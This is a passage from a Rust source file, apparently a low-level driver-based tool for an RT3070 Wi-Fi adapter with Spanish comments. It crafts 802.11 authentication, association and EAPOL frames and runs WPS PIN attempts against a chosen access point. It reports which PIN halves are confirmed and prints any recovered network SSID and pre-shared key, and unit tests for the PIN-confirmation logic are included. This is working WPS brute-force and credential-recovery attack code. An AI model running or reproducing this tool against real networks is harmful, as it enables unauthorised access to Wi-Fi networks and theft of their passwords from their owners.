                println!("RT3070_WPS_LOOP_STOP pin={}", String::from_utf8_lossy(&pin[..]));
                ("pin_confirmed".to_string(), *attempts)
            }
            Some(wps_proto::PinLoopStop::Cancelled { attempts }) => ("cancelled".to_string(), *attempts),
            Some(wps_proto::PinLoopStop::Aborted { attempts, reason }) => { println!("RT3070_WPS_LOOP_STOP reason={}", reason); ("aborted".to_string(), *attempts) }
            None => ("single".to_string(), 1u64),
        };
        let pin_ok = if rep.m4 && rep.m6 && !rep.cancelled
            && rep.cfg_error != Some(wps_proto::CFG_DEV_PWD_AUTH_FAILURE)
        {
            rep.pin.map(|p| String::from_utf8_lossy(&p[..]).into_owned())
        } else {
            None
        };
        if let Some(p) = &pin_ok {
            println!("RT3070_WPS_PIN={}", p);
        }
        println!("RT3070_WPS_PROBE_RESULT assoc={:?} identity={} m1={} m2={} m3={} m4={} m5={} m6={} m7={} m8={} cred={} eap_success={} cfg_error={:?} attempts={} loop={} pin=******** pin_ok={}", assoc_status, rep.identity, rep.m1, rep.m2, rep.m3, rep.m4, rep.m5, rep.m6, rep.m7, rep.m8, cred.is_some(), rep.eap_success, rep.cfg_error, attempts, loop_kind, pin_ok.as_deref().unwrap_or("none"));
        if let Some(c) = cred {
            let ssid_hex: String = c.ssid.as_bytes().iter().map(|b| format!("{b:02X}")).collect();
            let psk_hex: String = c.psk.iter().map(|b| format!("{b:02X}")).collect();
            let psk_ascii = String::from_utf8(c.psk.clone()).unwrap_or_else(|_| format!("hex:{psk_hex}"));
            println!("RT3070_WPS_CRED ssid_hex={} psk_hex={} auth={} encr={}", ssid_hex, psk_hex, c.auth_type, c.encr_type);
            println!("RT3070_WPS_CRED_OK ssid={} psk={}", c.ssid, psk_ascii);
        }
        return;
    }
    if mode != "assoc_probe" {
        eprintln!("Uso: rt3070_wps assoc_probe <SSID> <BSSID> <canal> [MAC propia] [listen_ms]");
        eprintln!("     rt3070_wps pin <SSID> <BSSID> <canal> <pin8|auto:P1:P2> [max_attempts] [delay_ms] [step_timeout_ms] [MAC]");
        std::process::exit(2);
    }
    let ssid = a.get(2).cloned().unwrap_or_default();
    let bssid = parse_mac(a.get(3).map(|s| s.as_str()).unwrap_or("00:00:00:00:00:00"));
    let chan: u8 = a.get(4).and_then(|s| s.parse().ok()).unwrap_or(1);
    let sta = parse_mac(a.get(5).map(|s| s.as_str()).unwrap_or("DE:AD:BE:EF:13:37"));
    let listen_ms: u64 = a.get(6).and_then(|s| s.parse().ok()).unwrap_or(2500);
    if ssid.is_empty() || ssid.len() > 32 {
        eprintln!("SSID invalido");
        std::process::exit(2);
    }

    let h = match open_rt3070() {
        Ok(h) => h,
        Err(e) => {
            eprintln!("open: {e:?}");
            std::process::exit(1);
        }
    };
    // Init completo EN ESTE proceso (incluye sonda de transporte BBP):
    // separado en otro proceso se pierde la elección de vía y la radio
    // puede quedar sorda (medido F2 primera corrida, cont.114).
    match init_radio(&h, chan, "rt2870.bin") {
        Ok(log) => {
            for l in &log {
                println!("init: {l}");
            }
        }
        Err(e) => {
            println!("RT3070_WPS_ASSOC_RESULT error=init {e}");
            std::process::exit(1);
        }
    }
    let dw0 = u32::from_le_bytes(sta[0..4].try_into().unwrap());
    let dw1 = (sta[4] as u32) | ((sta[5] as u32) << 8);
    let _ = reg_write(&h, MAC_ADDR_DW0, dw0);
    let _ = reg_write(&h, MAC_ADDR_DW1, dw1);
    let bw0 = u32::from_le_bytes(bssid[0..4].try_into().unwrap());
    let bw1 = (bssid[4] as u32) | ((bssid[5] as u32) << 8);
    let _ = reg_write(&h, MAC_BSSID_DW0, bw0);
    let _ = reg_write(&h, MAC_BSSID_DW1, bw1);
    let _ = rx_filter_monitor(&h);
    let _ = h.clear_halt(EP_RX);
    std::thread::sleep(Duration::from_millis(30));
    println!(
        "RT3070_WPS_ASSOC start ssid={ssid:?} bssid={} sta={} chan={chan}",
        mac_hex(&bssid),
        mac_hex(&sta)
    );

    // 0) Beacons 900 ms: contar y coger el RSN IE real del AP si viene.
    // Contadores RX del chip antes/despues: distinguen "radio sorda" de "AP mudo".
    let cnt0_before = reg_read(&h, RX_STA_CNT0).unwrap_or(0);
    let cnt1_before = reg_read(&h, RX_STA_CNT1).unwrap_or(0);
    let pre = listen(&h, 900);
    let dcrc = reg_read(&h, RX_STA_CNT0).unwrap_or(0).wrapping_sub(cnt0_before);
    let dcca = reg_read(&h, RX_STA_CNT1).unwrap_or(0).wrapping_sub(cnt1_before);
    println!("rx counters delta crc={dcrc} cca={dcca}");
    let beacons = pre.iter().filter(|w| { let (t, s, _, _) = fc_of(w); t == 0 && s == 8 }).count();
    let rsn_ie = rsn_ie_from_beacon(&pre, &bssid).unwrap_or_else(rsn_ie_generic);
    println!("pre-beacons={beacons} rsn_ie={}B", rsn_ie.len());

    // 1) Authentication open (hasta 3 intentos si no hay respuesta).
    let auth_frame = mgmt(0x00b0, &bssid, &sta, &bssid, &[0, 0, 1, 0, 0, 0]);
    let mut auth_status: Option<u16> = None;
    let mut auth_resp_count = 0u32;
    for attempt in 0..3 {
        if auth_status == Some(0) {
            break;
        }
        println!("Auth Request intento {}", attempt + 1);
        if attempt == 0 {
            println!("  auth_hex={}", auth_frame.iter().map(|b| format!("{b:02x}")).collect::<String>());
        }
        let _ = send(&h, &auth_frame, false);
        for w in listen(&h, 700) {
            let (ft, sub, _, _) = fc_of(&w);
            if ft == 0 && sub == 11 && w[10..16] == bssid && w.len() >= 30 { // Auth Resp body: AuthAlg(2)@24 + Seq(2)@26 + Status(2)@28.
                let status = u16::from_le_bytes([w[28], w[29]]);
                auth_resp_count += 1;
                auth_status = Some(status);
                println!("Auth Response status={status} (resp #{auth_resp_count})");
            }
        }
    }
    let auth_ok = auth_status == Some(0);
    println!("auth_ok={auth_ok}");

    // 2) Association Request con IE WPS (hasta 3 intentos sin respuesta).
    let mut body = vec![0x01, 0x04, 0x0a, 0x00];
    body.push(0);
    body.push(ssid.len() as u8);
    body.extend_from_slice(ssid.as_bytes());
    body.extend_from_slice(&rates_ie());
    body.extend_from_slice(&rsn_ie);
    body.extend_from_slice(&wps_assoc_ie());
    let assoc_frame = mgmt(0x0000, &bssid, &sta, &bssid, &body);
    let mut assoc_status: Option<u16> = None;
    let mut frames_total = 0usize;
    for attempt in 0..3 {
        if assoc_status == Some(0) {
            break;
        }
        println!("Assoc Request intento {} ({} B)", attempt + 1, assoc_frame.len());
        let _ = send(&h, &assoc_frame, false);
        let rx = listen(&h, listen_ms);
        frames_total += rx.len();
        for w in &rx {
            let (ft, sub, _, _) = fc_of(w);
            if ft == 0 && (sub == 1 || sub == 3) && w[10..16] == bssid && w.len() >= 28 { // Assoc/Reassoc Resp body: Capability(2)@24 + Status(2)@26 + AID(2)@28.
                let status = u16::from_le_bytes([w[26], w[27]]);
                assoc_status = Some(status);
                println!("Assoc Response sub={sub} status={status}");
            }
        }
    }
    let assoc_ok = assoc_status == Some(0);
    println!("assoc_ok={assoc_ok}");

    // 3) EAPOL-Start y escucha de Identity Request / primer EAP WFA.
    let mut identity = false;
    let mut eapol_frames = 0u32;
    if assoc_ok {
        let estart = eapol_start(&bssid, &sta);
        for _ in 0..2 {
            let _ = send(&h, &estart, false);
            std::thread::sleep(Duration::from_millis(150));
        }
        println!("EAPOL-Start enviado");
        let rx = listen(&h, 3000);
        frames_total += rx.len();
        for w in &rx {
            if let Some((code, etype)) = eapol_of(w, &bssid, &sta) {
                eapol_frames += 1;
                println!("EAPOL del AP: code={code} type=0x{etype:02x}");
                if code == 1 && etype == 1 {
                    identity = true;
                }
            }
        }
    }

    println!(
        "RT3070_WPS_ASSOC_RESULT auth_ok={} auth_status={:?} assoc_status={:?} identity={} eapol_frames={} frames={} beacons={}",
        auth_ok, auth_status, assoc_status, identity, eapol_frames, frames_total, beacons
    );
}

#[cfg(test)]
mod tests {
    use super::wps_proto::{PinAttemptOutcome, CFG_DEV_PWD_AUTH_FAILURE};
    use super::Rt3070WpsReport;

    #[test]
    fn rt3070_report_confirms_pin_when_m4_m6_even_without_m8() {
        let pin = *b"12345670";
        let rep = Rt3070WpsReport {
            associated: true, identity: true, m1: true, m2: true, m3: true,
            m4: true, m5: true, m6: true, m7: true, m8: false,
            eap_fail: false, eap_success: false, cfg_error: Some(0),
            cred: None, cancelled: false, inconclusive: None, pin: Some(pin),
        };
        assert_eq!(rep.outcome(), PinAttemptOutcome::PinConfirmed(pin));
    }

    #[test]
    fn rt3070_second_half_rejection_beats_pin_confirmation() {
        let pin = *b"12345670";
        let rep = Rt3070WpsReport {
            associated: true, identity: true, m1: true, m2: true, m3: true,
            m4: true, m5: true, m6: true, m7: false, m8: false,
            eap_fail: false, eap_success: false,
            cfg_error: Some(CFG_DEV_PWD_AUTH_FAILURE),
            cred: None, cancelled: false, inconclusive: None, pin: Some(pin),
        };
        assert_eq!(rep.outcome(), PinAttemptOutcome::SecondHalfRejected(CFG_DEV_PWD_AUTH_FAILURE));
    }
}
